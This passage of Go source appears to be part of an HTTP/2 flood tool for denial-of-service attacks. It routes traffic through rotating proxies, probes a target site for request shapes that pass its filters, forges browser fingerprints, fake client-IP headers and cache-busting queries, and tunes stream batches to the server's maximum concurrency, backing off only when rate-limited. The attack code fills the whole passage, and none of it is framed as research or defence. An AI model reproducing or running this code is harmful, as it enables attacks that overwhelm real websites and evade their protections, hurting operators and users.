		pass, _ = proxyURL.User.Password()
		hasAuth = true
	}

	methods := []byte{0x00}
	if hasAuth {
		methods = []byte{0x00, 0x02}
	}
	greeting := append([]byte{0x05, byte(len(methods))}, methods...)
	if _, err := conn.Write(greeting); err != nil {
		return err
	}

	resp := make([]byte, 2)
	if _, err := io.ReadFull(conn, resp); err != nil {
		return err
	}
	if resp[0] != 0x05 {
		return fmt.Errorf("bad socks5 version: %d", resp[0])
	}
	switch resp[1] {
	case 0x00:
	case 0x02:
		if !hasAuth {
			return fmt.Errorf("socks5 auth required but no creds")
		}
		authReq := []byte{0x01, byte(len(user))}
		authReq = append(authReq, []byte(user)...)
		authReq = append(authReq, byte(len(pass)))
		authReq = append(authReq, []byte(pass)...)
		if _, err := conn.Write(authReq); err != nil {
			return err
		}
		authResp := make([]byte, 2)
		if _, err := io.ReadFull(conn, authResp); err != nil {
			return err
		}
		if authResp[1] != 0x00 {
			return fmt.Errorf("socks5 auth rejected")
		}
	case 0xFF:
		return fmt.Errorf("socks5 no acceptable methods")
	default:
		return fmt.Errorf("socks5 unknown method: %d", resp[1])
	}

	portNum, _ := strconv.Atoi(port)
	req := []byte{0x05, 0x01, 0x00, 0x03, byte(len(host))}
	req = append(req, []byte(host)...)
	req = append(req, byte(portNum>>8), byte(portNum))
	if _, err := conn.Write(req); err != nil {
		return err
	}

	hdr := make([]byte, 4)
	if _, err := io.ReadFull(conn, hdr); err != nil {
		return err
	}
	if hdr[0] != 0x05 || hdr[1] != 0x00 {
		return fmt.Errorf("socks5 connect error %d", hdr[1])
	}
	var addrLen int
	switch hdr[3] {
	case 0x01:
		addrLen = 4
	case 0x03:
		lb := make([]byte, 1)
		if _, err := io.ReadFull(conn, lb); err != nil {
			return err
		}
		addrLen = int(lb[0])
	case 0x04:
		addrLen = 16
	default:
		return fmt.Errorf("socks5 bad atyp: %d", hdr[3])
	}
	discard := make([]byte, addrLen+2)
	if _, err := io.ReadFull(conn, discard); err != nil {
		return err
	}
	return nil
}

func dialTLS(ctx context.Context, host string, alpn []string, proxy *url.URL) (*tls.Conn, error) {
	var raw net.Conn
	var err error
	if proxy != nil {
		raw, err = dialProxyContext(ctx, proxy, host, "443")
	} else {
		dialer := net.Dialer{Timeout: DialTimeout}
		raw, err = dialer.DialContext(ctx, "tcp", net.JoinHostPort(host, "443"))
		if err == nil {
			if tcp, ok := raw.(*net.TCPConn); ok {
				tcp.SetNoDelay(true)
			}
		}
	}
	if err != nil {
		return nil, err
	}

	disarm := closeOnCancel(ctx, raw)
	defer disarm()

	cfg := &tls.Config{
		InsecureSkipVerify: true,
		ServerName:         host,
		MinVersion:         tls.VersionTLS12,
		MaxVersion:         tls.VersionTLS13,
		NextProtos:         alpn,
		ClientSessionCache: sharedSessionCache,
	}
	raw.SetDeadline(time.Now().Add(4 * time.Second))
	c := tls.Client(raw, cfg)
	if err := c.HandshakeContext(ctx); err != nil {
		c.Close()
		return nil, err
	}
	raw.SetDeadline(time.Time{})
	return c, nil
}

func dialTLSWithRetry(ctx context.Context, host string, alpn []string, maxAttempts int) (*tls.Conn, error) {
	var lastErr error
	if len(proxyPool) > 0 {
		for i := 0; i < maxAttempts; i++ {
			if ctx.Err() != nil {
				break
			}
			p := proxyPool[rand.IntN(len(proxyPool))]
			c, err := dialTLS(ctx, host, alpn, p)
			if err == nil {
				return c, nil
			}
			lastErr = err
		}
		if ctx.Err() == nil {
			c, err := dialTLS(ctx, host, alpn, nil)
			if err == nil {
				return c, nil
			}
			lastErr = err
		}
	} else {
		c, err := dialTLS(ctx, host, alpn, nil)
		if err == nil {
			return c, nil
		}
		lastErr = err
	}
	if lastErr == nil {
		lastErr = fmt.Errorf("all proxy attempts failed")
	}
	return nil, lastErr
}

type probeConn struct {
	conn   *tls.Conn
	host   string
	reader *bufio.Reader
}

func (p *probeConn) ensure() error {
	if p.conn != nil {
		return nil
	}
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	c, err := dialTLSWithRetry(ctx, p.host, []string{"http/1.1"}, 3)
	if err != nil {
		return err
	}
	p.conn = c
	p.reader = bufio.NewReader(c)
	return nil
}

func (p *probeConn) close() {
	if p.conn != nil {
		p.conn.SetWriteDeadline(time.Now().Add(time.Second))
		p.conn.Close()
		p.conn = nil
		p.reader = nil
	}
}

func (p *probeConn) request(method, path string, headers []headerItem) (int, error) {
	if err := p.ensure(); err != nil {
		return 0, err
	}
	p.conn.SetDeadline(time.Now().Add(8 * time.Second))

	var buf bytes.Buffer
	buf.WriteString(method)
	buf.WriteByte(' ')
	buf.WriteString(path)
	buf.WriteString(" HTTP/1.1\r\n")
	buf.WriteString("host: ")
	buf.WriteString(p.host)
	buf.WriteString("\r\n")
	for _, h := range headers {
		buf.WriteString(h.name)
		buf.WriteString(": ")
		buf.WriteString(h.value)
		buf.WriteString("\r\n")
	}
	buf.WriteString("connection: keep-alive\r\n\r\n")

	if _, err := p.conn.Write(buf.Bytes()); err != nil {
		p.close()
		return 0, err
	}

	statusLine, err := p.reader.ReadString('\n')
	if err != nil {
		p.close()
		return 0, err
	}
	line := strings.TrimSpace(statusLine)
	parts := strings.SplitN(line, " ", 3)
	if len(parts) < 2 || !strings.HasPrefix(parts[0], "HTTP/") {
		p.close()
		return 0, fmt.Errorf("bad status: %q", line)
	}
	status, err := strconv.Atoi(parts[1])
	if err != nil {
		p.close()
		return 0, err
	}

	var contentLength int64 = -1
	var chunked bool
	for {
		h, err := p.reader.ReadString('\n')
		if err != nil {
			p.close()
			return status, nil
		}
		trimmed := strings.TrimRight(h, "\r\n")
		if trimmed == "" {
			break
		}
		lower := strings.ToLower(trimmed)
		if strings.HasPrefix(lower, "content-length:") {
			v := strings.TrimSpace(trimmed[len("content-length:"):])
			if n, err := strconv.ParseInt(v, 10, 64); err == nil {
				contentLength = n
			}
		} else if strings.HasPrefix(lower, "transfer-encoding:") && strings.Contains(lower, "chunked") {
			chunked = true
		}
	}

	if chunked {
		for {
			line, err := p.reader.ReadString('\n')
			if err != nil {
				p.close()
				return status, nil
			}
			line = strings.TrimSpace(line)
			if idx := strings.Index(line, ";"); idx >= 0 {
				line = line[:idx]
			}
			size, err := strconv.ParseInt(line, 16, 64)
			if err != nil {
				p.close()
				return status, nil
			}
			if size == 0 {
				for {
					tl, err := p.reader.ReadString('\n')
					if err != nil {
						p.close()
						return status, nil
					}
					if tl == "\r\n" || tl == "\n" {
						break
					}
				}
				break
			}
			if _, err := io.CopyN(io.Discard, p.reader, size); err != nil {
				p.close()
				return status, nil
			}
			p.reader.ReadString('\n')
		}
	} else if contentLength > 0 {
		if _, err := io.CopyN(io.Discard, p.reader, contentLength); err != nil {
			p.close()
			return status, nil
		}
	}

	return status, nil
}

func http1Status(status int) bool {
	return status == 200 || status == 201 || status == 204 ||
		status == 301 || status == 302 || status == 303 || status == 304 ||
		status == 307 || status == 308
}

func PMP(host, path string) int {
	pc := &probeConn{host: host}
	defer pc.close()
	sizes := []int{64, 128, 256, 512, 1024, 2048, 4096, 8192}
	berhasil := 0
	for _, size := range sizes {
		testPath := path + "?big=" + strings.Repeat("x", size)
		st, err := pc.request("HEAD", testPath, []headerItem{{"user-agent", "Mozilla/5.0"}})
		if err != nil {
			break
		}
		if http1Status(st) {
			berhasil = size
		} else {
			break
		}
	}
	return berhasil
}

func PMH(host, path string) int {
	pc := &probeConn{host: host}
	defer pc.close()
	sizes := []int{512, 1024, 2048, 4096, 8192, 16384}
	berhasil := 0
	for _, size := range sizes {
		h := []headerItem{
			{"user-agent", "Mozilla/5.0"},
			{"x-large-data", strings.Repeat("x", size)},
		}
		st, err := pc.request("HEAD", path, h)
		if err != nil {
			break
		}
		if http1Status(st) {
			berhasil = size
		} else {
			break
		}
	}
	return berhasil
}

func PHR(host, path string) supportedHeaders {
	pc := &probeConn{host: host}
	defer pc.close()
	names := []string{
		"x-original-url",
		"x-forwarded-host",
		"x-request-id",
		"cdn-loop",
		"cf-connecting-ip",
		"true-client-ip",
	}
	rng := newWorkerRng()
	fake := fakeIP(rng)
	var result supportedHeaders
	for _, h := range names {
		var v string
		switch h {
		case "x-original-url":
			v = "/" + RST(rng, 8)
		case "x-forwarded-host":
			v = host
		case "x-request-id":
			v = strconv.FormatInt(int64(rng.Uint64()>>1), 16)
		case "cdn-loop":
			v = "cloudflare"
		case "cf-connecting-ip", "true-client-ip":
			v = fake
		}
		st, err := pc.request("HEAD", path, []headerItem{
			{"user-agent", "Mozilla/5.0"},
			{h, v},
		})
		ok := err == nil && http1Status(st)
		switch h {
		case "x-original-url":
			result.OriginalURL = ok
		case "x-forwarded-host":
			result.ForwardedHost = ok
		case "x-request-id":
			result.RequestID = ok
		case "cdn-loop":
			result.CDNLoop = ok
		case "cf-connecting-ip":
			result.CFConnecting = ok
		case "true-client-ip":
			result.TrueClientIP = ok
		}
	}
	return result
}

func HSUPPORT(host string) string {
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	c, err := dialTLSWithRetry(ctx, host, []string{"h2", "http/1.1"}, 3)
	if err != nil {
		return "unknown"
	}
	defer func() {
		c.SetWriteDeadline(time.Now().Add(time.Second))
		c.Close()
	}()
	proto := c.ConnectionState().NegotiatedProtocol
	switch proto {
	case "h2":
		return "H2"
	case "http/1.1":
		return "H1"
	}
	return "H1"
}

func ORIGIN_REFERER(host, path string) []originRefererPair {
	type candidate struct {
		origin  string
		referer string
	}

	candidates := []candidate{
		{"", ""},
		{"https://" + host, "https://" + host + "/"},
		{"https://www.google.com", "https://www.google.com/search?q=" + host},
		{"https://www.bing.com", "https://www.bing.com/search?q=" + host},
		{"https://www.yahoo.com", "https://www.yahoo.com/search?p=" + host},
	}

	type testCase struct {
		origin  string
		referer string
		kind    string
	}

	var tests []testCase
	for _, c := range candidates {
		if c.origin == "" && c.referer == "" {
			tests = append(tests, testCase{kind: "none"})
			continue
		}
		if c.origin != "" && c.referer != "" {
			tests = append(tests, testCase{c.origin, c.referer, "both"})
		}
		if c.origin != "" {
			tests = append(tests, testCase{c.origin, "", "origin-only"})
		}
		if c.referer != "" {
			tests = append(tests, testCase{"", c.referer, "referer-only"})
		}
	}

	results := make([]bool, len(tests))
	work := make(chan int, len(tests))
	for i := range tests {
		work <- i
	}
	close(work)

	const numWorkers = 4
	var wg sync.WaitGroup
	for w := 0; w < numWorkers; w++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			pc := &probeConn{host: host}
			defer pc.close()
			for i := range work {
				tc := tests[i]
				h := []headerItem{{"user-agent", "Mozilla/5.0"}}
				if tc.origin != "" {
					h = append(h, headerItem{"origin", tc.origin})
				}
				if tc.referer != "" {
					h = append(h, headerItem{"referer", tc.referer})
				}
				st, err := pc.request("HEAD", path, h)
				if err != nil {
					st, err = pc.request("HEAD", path, h)
				}
				results[i] = err == nil && http1Status(st)
			}
		}()
	}
	wg.Wait()

	var pairs []originRefererPair
	seen := make(map[string]bool)
	for i, tc := range tests {
		if !results[i] {
			continue
		}
		var p originRefererPair
		switch tc.kind {
		case "none":
			p = originRefererPair{}
		case "both":
			p = originRefererPair{tc.origin, tc.referer}
		case "origin-only":
			p = originRefererPair{tc.origin, ""}
		case "referer-only":
			p = originRefererPair{"", tc.referer}
		}
		key := p.Origin + "|" + p.Referer
		if !seen[key] {
			seen[key] = true
			pairs = append(pairs, p)
		}
	}
	if len(pairs) == 0 {
		pairs = append(pairs, originRefererPair{})
	}
	return pairs
}

func UA_TEST(host, path string) []string {
	pc := &probeConn{host: host}
	defer pc.close()
	uas := []string{
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:135.0) Gecko/20100101 Firefox/135.0",
		"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36",
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36 Edg/145.0.0.0",
	}
	var valid []string
	for _, ua := range uas {
		st, err := pc.request("HEAD", path, []headerItem{{"user-agent", ua}})
		if err != nil {
			continue
		}
		if http1Status(st) {
			valid = append(valid, ua)
		}
	}
	if len(valid) == 0 {
		valid = append(valid, uas[0])
	}
	return valid
}

func ENCOD(host, path string) []string {
	pc := &probeConn{host: host}
	defer pc.close()
	encs := []string{
		"gzip, deflate, br, zstd",
		"gzip, deflate, br",
		"gzip, deflate",
		"gzip",
		"br",
		"identity",
	}
	var valid []string
	for _, enc := range encs {
		st, err := pc.request("HEAD", path, []headerItem{
			{"user-agent", "Mozilla/5.0"},
			{"accept-encoding", enc},
		})
		if err != nil {
			continue
		}
		if http1Status(st) {
			valid = append(valid, enc)
		}
	}
	if len(valid) == 0 {
		valid = append(valid, "gzip, deflate, br, zstd")
	}
	return valid
}

func CACH(host, path string) []string {
	pc := &probeConn{host: host}
	defer pc.close()
	ccs := []string{"no-cache", "no-store", "max-age=0", "must-revalidate"}
	var valid []string
	for _, cc := range ccs {
		st, err := pc.request("HEAD", path, []headerItem{
			{"user-agent", "Mozilla/5.0"},
			{"cache-control", cc},
		})
		if err != nil {
			continue
		}
		if http1Status(st) {
			valid = append(valid, cc)
		}
	}
	if len(valid) == 0 {
		valid = append(valid, "no-cache")
	}
	return valid
}

const (
	RSTProtocolError = 0x01
	RSTRefusedStream = 0x07
	RSTCancel        = 0x08
	RSTEnhanceCalm   = 0x0B
)

type H2Conn struct {
	tlsConn              *tls.Conn
	encoder              *HpackEncoder
	writeMu              sync.Mutex
	streamID             uint32
	closed               int32
	goaway               int32
	lastGoawayStream     uint32
	maxFrameSize         uint32
	maxConcurrentStreams uint32
	maxHeaderListSize    uint32
	activeStreams        int32
	streamDoneCh         chan struct{}
	drainWG              sync.WaitGroup
	settingsSeen         int32
	settingsCh           chan struct{}
	adaptiveBatch        int32
	rstRefusedCount      int32
	rstCalmCount         int32
	refusedCh            chan uint32
	connSendWindow       int64
	streamSendWindow     int64
}

func openH2Conn(ctx context.Context, host string, proxy *url.URL) (*H2Conn, error) {
	c, err := dialTLS(ctx, host, []string{"h2"}, proxy)
	if err != nil {
		return nil, err
	}

	disarm := closeOnCancel(ctx, c)
	defer disarm()

	if c.ConnectionState().NegotiatedProtocol != "h2" {
		c.Close()
		return nil, fmt.Errorf("alpn h2 refused")
	}

	var initBuf bytes.Buffer
	initBuf.Write(preface)
	initBuf.Write(buildInitialSettings())
	initBuf.Write(connWindowUpdate)
	if _, err := c.Write(initBuf.Bytes()); err != nil {
		c.Close()
		return nil, err
	}

	enc := NewHpackEncoder()

	conn := &H2Conn{
		tlsConn:              c,
		encoder:              enc,
		maxFrameSize:         16384,
		maxConcurrentStreams: 100,
		maxHeaderListSize:    0,
		streamDoneCh:         make(chan struct{}, 1),
		settingsCh:           make(chan struct{}, 1),
		adaptiveBatch:        BatchSize,
		refusedCh:            make(chan uint32, RefusedChBufSize),
		connSendWindow:       65535,
		streamSendWindow:     65535,
	}

	return conn, nil
}

func (c *H2Conn) isClosed() bool  { return atomic.LoadInt32(&c.closed) == 1 }
func (c *H2Conn) hadGoaway() bool { return atomic.LoadInt32(&c.goaway) > 0 }

func (c *H2Conn) close() {
	if atomic.CompareAndSwapInt32(&c.closed, 0, 1) {
		c.tlsConn.SetWriteDeadline(time.Now().Add(time.Second))
		c.tlsConn.Close()
	}
}

func (c *H2Conn) nextStreamID() (uint32, bool) {
	for {
		cur := atomic.LoadUint32(&c.streamID)
		if cur >= uint32(MaxStreamID-1) {
			return 0, false
		}
		var next uint32
		if cur == 0 {
			next = 1
		} else {
			next = cur + 2
		}
		if atomic.CompareAndSwapUint32(&c.streamID, cur, next) {
			return next, true
		}
	}
}

func (c *H2Conn) signalStreamDone() {
	rpsDone.Add(1)
	for {
		cur := atomic.LoadInt32(&c.activeStreams)
		if cur <= 0 {
			return
		}
		if atomic.CompareAndSwapInt32(&c.activeStreams, cur, cur-1) {
			select {
			case c.streamDoneCh <- struct{}{}:
			default:
			}
			return
		}
	}
}

func (c *H2Conn) signalSettingsSeen() {
	if atomic.CompareAndSwapInt32(&c.settingsSeen, 0, 1) {
		select {
		case c.settingsCh <- struct{}{}:
		default:
		}
	}
}

func (c *H2Conn) waitSettings(ctx context.Context, d time.Duration) bool {
	if atomic.LoadInt32(&c.settingsSeen) == 1 {
		return true
	}
	timer := time.NewTimer(d)
	defer timer.Stop()
	select {
	case <-c.settingsCh:
		return true
	case <-timer.C:
		return false
	case <-ctx.Done():
		return false
	}
}

func (c *H2Conn) getAdaptiveBatch() int {
	v := int(atomic.LoadInt32(&c.adaptiveBatch))
	if v < 1 {
		v = 1
	}
	maxC := int(atomic.LoadUint32(&c.maxConcurrentStreams))
	if maxC <= 0 {
		maxC = 100
	}
	if maxC > MaxBatchCap {
		maxC = MaxBatchCap
	}
	if v > maxC {
		v = maxC
	}
	return v
}

func (c *H2Conn) reduceAdaptiveBatch() {
	for {
		cur := atomic.LoadInt32(&c.adaptiveBatch)
		next := cur / 2
		if next < 1 {
			next = 1
		}
		if next == cur {
			return
		}
		if atomic.CompareAndSwapInt32(&c.adaptiveBatch, cur, next) {
			return
		}
	}
}

func (c *H2Conn) raiseAdaptiveBatch(step int32) {
	for {
		cur := atomic.LoadInt32(&c.adaptiveBatch)
		next := cur + step
		maxC := int(atomic.LoadUint32(&c.maxConcurrentStreams))
		if maxC <= 0 {
			maxC = 100
		}
		if maxC > MaxBatchCap {
			maxC = MaxBatchCap
		}
		if next > int32(maxC) {
			next = int32(maxC)
		}
		if next == cur {
			return
		}
		if atomic.CompareAndSwapInt32(&c.adaptiveBatch, cur, next) {
			return
		}
	}
}

func (c *H2Conn) jumpAdaptiveBatch() {
	maxC := int(atomic.LoadUint32(&c.maxConcurrentStreams))
	if maxC <= 0 {
		maxC = 100
	}
	if maxC > MaxBatchCap {
		maxC = MaxBatchCap
	}
	for {
		cur := atomic.LoadInt32(&c.adaptiveBatch)
		if int(cur) >= maxC {
			return
		}
		if atomic.CompareAndSwapInt32(&c.adaptiveBatch, cur, int32(maxC)) {
			return
		}
	}
}

type pendingContState struct {
	streamID  uint32
	endStream bool
}

func (c *H2Conn) drain(ctx context.Context) {
	hdr := make([]byte, 9)
	buf := make([]byte, DrainBufSize)

	connWindow := ConnWindowSize
	halfConnWindow := ConnWindowSize / 2
	halfStreamWindow := OurInitialWindow / 2
	streamWindows := make(map[uint32]int64)

	var expectingContinuation bool
	var expectingContinuationStream uint32
	var pendingCont pendingContState

	for ctx.Err() == nil && !c.isClosed() {
		c.tlsConn.SetReadDeadline(time.Now().Add(10 * time.Second))
		if _, err := io.ReadFull(c.tlsConn, hdr); err != nil {
			c.close()
			return
		}
		length := binary.BigEndian.Uint32(hdr[0:4]) >> 8
		ftype := hdr[3]
		flags := hdr[4]
		streamID := binary.BigEndian.Uint32(hdr[5:9]) & 0x7fffffff

		var payload []byte
		if length > 0 {
			if length > uint32(len(buf)) {
				remaining := length
				for remaining > 0 {
					chunk := remaining
					if chunk > uint32(len(buf)) {
						chunk = uint32(len(buf))
					}
					if _, err := io.ReadFull(c.tlsConn, buf[:chunk]); err != nil {
						c.close()
						return
					}
					remaining -= chunk
				}
			} else {
				payload = buf[:length]
				if _, err := io.ReadFull(c.tlsConn, payload); err != nil {
					c.close()
					return
				}
			}
		}

		if expectingContinuation {
			if ftype != 0x09 || streamID != expectingContinuationStream {
				c.close()
				return
			}
		} else if ftype == 0x09 {
			c.close()
			return
		}

		switch ftype {
		case 0x00:
			if length > 0 {
				connWindow -= int64(length)
				if connWindow < halfConnWindow {
					inc := uint32(ConnWindowSize - connWindow)
					c.writeRaw(buildWindowUpdate(0, inc))
					connWindow = ConnWindowSize
				}

				sw, ok := streamWindows[streamID]
				if !ok {
					sw = OurInitialWindow
				}
				sw -= int64(length)
				if sw < halfStreamWindow {
					inc := uint32(OurInitialWindow - sw)
					c.writeRaw(buildWindowUpdate(streamID, inc))
					sw = OurInitialWindow
				}
				streamWindows[streamID] = sw
				if len(streamWindows) > 4096 {
					streamWindows = make(map[uint32]int64)
				}
			}
			if flags&0x01 != 0 && streamID > 0 {
				c.signalStreamDone()
				delete(streamWindows, streamID)
			}

		case 0x01:
			hasEndStream := flags&0x01 != 0
			hasEndHeaders := flags&0x04 != 0
			if hasEndHeaders {
				if hasEndStream && streamID > 0 {
					c.signalStreamDone()
				}
			} else {
				expectingContinuation = true
				expectingContinuationStream = streamID
				if hasEndStream {
					pendingCont.streamID = streamID
					pendingCont.endStream = true
				}
			}

		case 0x02:
		case 0x03:
			if streamID > 0 {
				var errorCode uint32
				if len(payload) >= 4 {
					errorCode = binary.BigEndian.Uint32(payload[0:4])
				}
				switch errorCode {
				case RSTEnhanceCalm:
					atomic.AddInt32(&c.rstCalmCount, 1)
					c.reduceAdaptiveBatch()
				case RSTRefusedStream:
					atomic.AddInt32(&c.rstRefusedCount, 1)
					select {
					case c.refusedCh <- streamID:
					default:
					}
				case RSTCancel:
				case RSTProtocolError:
				default:
				}
				c.signalStreamDone()
				delete(streamWindows, streamID)
			}

		case 0x04:
			if flags&0x01 == 0 {
				if len(payload) >= 6 {
					for i := 0; i+6 <= len(payload); i += 6 {
						id := binary.BigEndian.Uint16(payload[i : i+2])
						val := binary.BigEndian.Uint32(payload[i+2 : i+6])
						switch id {
						case 0x01:
							if val > 0 && int(val) < int(c.encoder.maxSize.Load()) {
								c.encoder.maxSize.Store(int32(val))
								c.encoder.pendingTableSizeUpdate.Store(true)
							}
						case 0x03:
							if val > 0 && val <= 10000 {
								atomic.StoreUint32(&c.maxConcurrentStreams, val)
							}
						case 0x04:
							if val <= 0x7fffffff {
								atomic.StoreInt64(&c.streamSendWindow, int64(val))
							}
						case 0x05:
							if val >= 16384 && val <= 16777215 {
								atomic.StoreUint32(&c.maxFrameSize, val)
							}
						case 0x06:
							if val > 0 {
								atomic.StoreUint32(&c.maxHeaderListSize, val)
							}
						}
					}
				}
				c.signalSettingsSeen()
				c.writeRaw(settingsAck)
			}

		case 0x05:
			if streamID > 0 {
				var rst [13]byte
				binary.BigEndian.PutUint32(rst[0:4], uint32(4)<<8|0x03)
				rst[4] = 0x00
				binary.BigEndian.PutUint32(rst[5:9], streamID)
				binary.BigEndian.PutUint32(rst[9:13], 0x1)
				c.writeRaw(rst[:])
			}

		case 0x06:
			if flags&0x01 == 0 && len(payload) == 8 {
				var pong [17]byte
				binary.BigEndian.PutUint32(pong[0:4], 8<<8|0x06)
				pong[4] = 0x01
				copy(pong[9:17], payload)
				c.writeRaw(pong[:])
			}

		case 0x07:
			atomic.StoreInt32(&c.goaway, 1)
			if len(payload) >= 8 {
				lastStream := binary.BigEndian.Uint32(payload[0:4]) & 0x7fffffff
				atomic.StoreUint32(&c.lastGoawayStream, lastStream)
			}
			c.close()
			return

		case 0x08:
			if len(payload) == 4 && flags == 0 {
				increment := binary.BigEndian.Uint32(payload[0:4]) & 0x7fffffff
				if increment == 0 {
					c.close()
					return
				}
				if streamID == 0 {
					newWin := atomic.LoadInt64(&c.connSendWindow) + int64(increment)
					if newWin > 0x7fffffff {
						c.close()
						return
					}
					atomic.StoreInt64(&c.connSendWindow, newWin)
				}
			}

		case 0x09:
			if flags&0x04 != 0 {
				expectingContinuation = false
				if pendingCont.endStream && pendingCont.streamID == streamID {
					c.signalStreamDone()
					pendingCont.endStream = false
					pendingCont.streamID = 0
				}
			}

		case 0x0b:
		}
	}
}

func (c *H2Conn) writeRaw(data []byte) error {
	if c.isClosed() {
		return fmt.Errorf("closed")
	}
	c.writeMu.Lock()
	c.tlsConn.SetWriteDeadline(time.Now().Add(5 * time.Second))
	_, err := c.tlsConn.Write(data)
	c.writeMu.Unlock()
	if err != nil {
		c.close()
	}
	return err
}

func pick(rng *rand.Rand, s []string) string {
	if len(s) == 0 {
		return ""
	}
	return s[rng.IntN(len(s))]
}

func generateRequest(rng *rand.Rand, host, path string, cfg probeConfig, maxHeaderList uint32) []headerItem {
	profiles := cfg.ValidProfiles
	if len(profiles) == 0 {
		profiles = PFS
	}
	prof := profiles[rng.IntN(len(profiles))]

	isFirefox := prof.IsFirefox
	ua := prof.UA

	enc := prof.Encoding
	if len(cfg.ValidEncodings) > 0 && !contains(cfg.ValidEncodings, enc) {
		enc = cfg.ValidEncodings[rng.IntN(len(cfg.ValidEncodings))]
	}

	cc := pick(rng, cfg.ValidCache)
	if cc == "" {
		cc = "no-cache"
	}

	var secFetchMode, secFetchDest, secFetchUser string
	switch rng.IntN(10) {
	case 0, 1, 2, 3, 4:
		secFetchMode = "no-cors"
		secFetchDest = "empty"
	case 5, 6, 7:
		secFetchMode = "cors"
		secFetchDest = "empty"
	default:
		secFetchMode = "navigate"
		secFetchDest = "document"
		secFetchUser = "?1"
	}

	var pair originRefererPair
	validPairs := cfg.ValidOriginReferers
	if secFetchMode == "navigate" {
		var filtered []originRefererPair
		for _, p := range validPairs {
			if p.Origin == "" {
				filtered = append(filtered, p)
			}
		}
		if len(filtered) > 0 {
			validPairs = filtered
		} else {
			validPairs = []originRefererPair{{}}
		}
	}
	if len(validPairs) > 0 {
		pair = validPairs[rng.IntN(len(validPairs))]
	}
	origin := pair.Origin
	referer := pair.Referer

	final := path
	if rng.IntN(4) == 0 {
		if strings.HasSuffix(final, "/") {
			final += "/"
		} else {
			final += "//"
		}
	}

	var q strings.Builder
	q.Grow(128)
	n := 1 + rng.IntN(2)
	for i := 0; i < n; i++ {
		if i > 0 {
			q.WriteByte('&')
		}
		key := CBP[rng.IntN(len(CBP))]
		val := strconv.FormatInt(int64(rng.Uint64()>>1), 10)
		q.WriteString(key)
		q.WriteByte('=')
		q.WriteString(val)
	}

	if cfg.MaxPath > 0 && rng.IntN(2) == 0 {
		currentLen := len(final) + 1 + q.Len() + len("&big=")
		if cfg.MaxPath > currentLen+64 {
			maxPad := cfg.MaxPath - currentLen
			padSize := 64 + rng.IntN(maxPad-64)
			q.WriteString("&big=")
			q.WriteString(RST(rng, padSize))
		}
	} else if rng.IntN(100) < 40 {
		q.WriteString("&big=")
		q.WriteString(RST(rng, 10+rng.IntN(21)))
	}

	if rng.IntN(10) == 0 {
		q.WriteByte('&')
		q.WriteString(RST(rng, 8))
		q.WriteByte('=')
		q.WriteString(RST(rng, 12))
	}
	final += "?" + q.String()

	var secFetchSite string
	switch secFetchMode {
	case "navigate":
		if origin == "https://"+host || referer == "https://"+host+"/" {
			secFetchSite = "same-origin"
		} else if referer != "" {
			secFetchSite = "cross-site"
		} else {
			secFetchSite = "none"
		}
	default:
		if origin == "https://"+host {
			secFetchSite = "same-origin"
		} else {
			secFetchSite = "cross-site"
		}
	}

	h := make([]headerItem, 0, 32)

	if isFirefox {
		h = append(h,
			headerItem{":method", "GET"},
			headerItem{":path", final},
			headerItem{":authority", host},
			headerItem{":scheme", "https"},
			headerItem{"user-agent", ua},
			headerItem{"accept", prof.Accept},
			headerItem{"accept-language", prof.Lang},
			headerItem{"accept-encoding", enc},
			headerItem{"sec-fetch-dest", secFetchDest},
			headerItem{"sec-fetch-mode", secFetchMode},
			headerItem{"sec-fetch-site", secFetchSite},
		)
		if secFetchUser != "" {
			h = append(h, headerItem{"sec-fetch-user", secFetchUser})
		}
	} else {
		h = append(h,
			headerItem{":method", "GET"},
			headerItem{":authority", host},
			headerItem{":scheme", "https"},
			headerItem{":path", final},
		)
		if prof.SecChUa != "" {
			h = append(h,
				headerItem{"sec-ch-ua", prof.SecChUa},
				headerItem{"sec-ch-ua-mobile", prof.SecChUaMov},
				headerItem{"sec-ch-ua-platform", prof.SecChUaPlat},
			)
			if secFetchMode == "navigate" && prof.SecChUaFullVersionList != "" {
				h = append(h, headerItem{"sec-ch-ua-full-version-list", prof.SecChUaFullVersionList})
			}
		}
		h = append(h,
			headerItem{"user-agent", ua},
			headerItem{"accept", prof.Accept},
			headerItem{"sec-fetch-site", secFetchSite},
			headerItem{"sec-fetch-mode", secFetchMode},
		)
		if secFetchUser != "" {
			h = append(h, headerItem{"sec-fetch-user", secFetchUser})
		}
		h = append(h,
			headerItem{"sec-fetch-dest", secFetchDest},
			headerItem{"accept-encoding", enc},
			headerItem{"accept-language", prof.Lang},
		)
	}

	h = append(h, headerItem{"cache-control", cc})

	if rng.IntN(3) == 0 {
		h = append(h, headerItem{"if-modified-since", cachedIMSSince[rng.IntN(len(cachedIMSSince))]})
	}

	h = append(h, headerItem{"range", "bytes=0-"})
	h = append(h, headerItem{"if-none-match", `"` + RST(rng, 16) + `"`})

	if origin != "" {
		h = append(h, headerItem{"origin", origin})
	}
	if referer != "" {
		h = append(h, headerItem{"referer", referer})
	}

	if prof.DNT != "" {
		h = append(h, headerItem{"dnt", prof.DNT})
	}
	if cfg.HTTPVersion == "H2" {
		h = append(h, headerItem{"te", "trailers"})
	}
	if secFetchMode == "cors" {
		h = append(h, headerItem{"access-control-request-method", "GET"})
	}

	if cfg.Supported.OriginalURL && rng.IntN(3) == 0 {
		h = append(h, headerItem{"x-original-url", "/" + RST(rng, 8)})
	}
	if cfg.Supported.ForwardedHost && rng.IntN(3) == 0 {
		h = append(h, headerItem{"x-forwarded-host", host})
	}
	if cfg.Supported.RequestID && rng.IntN(3) == 0 {
		h = append(h, headerItem{"x-request-id", strconv.FormatInt(int64(rng.Uint64()>>1), 16)})
	}
	if cfg.Supported.CDNLoop && rng.IntN(4) == 0 {
		h = append(h, headerItem{"cdn-loop", "cloudflare"})
	}
	if cfg.Supported.CFConnecting && rng.IntN(4) == 0 {
		h = append(h, headerItem{"cf-connecting-ip", fakeIP(rng)})
	}
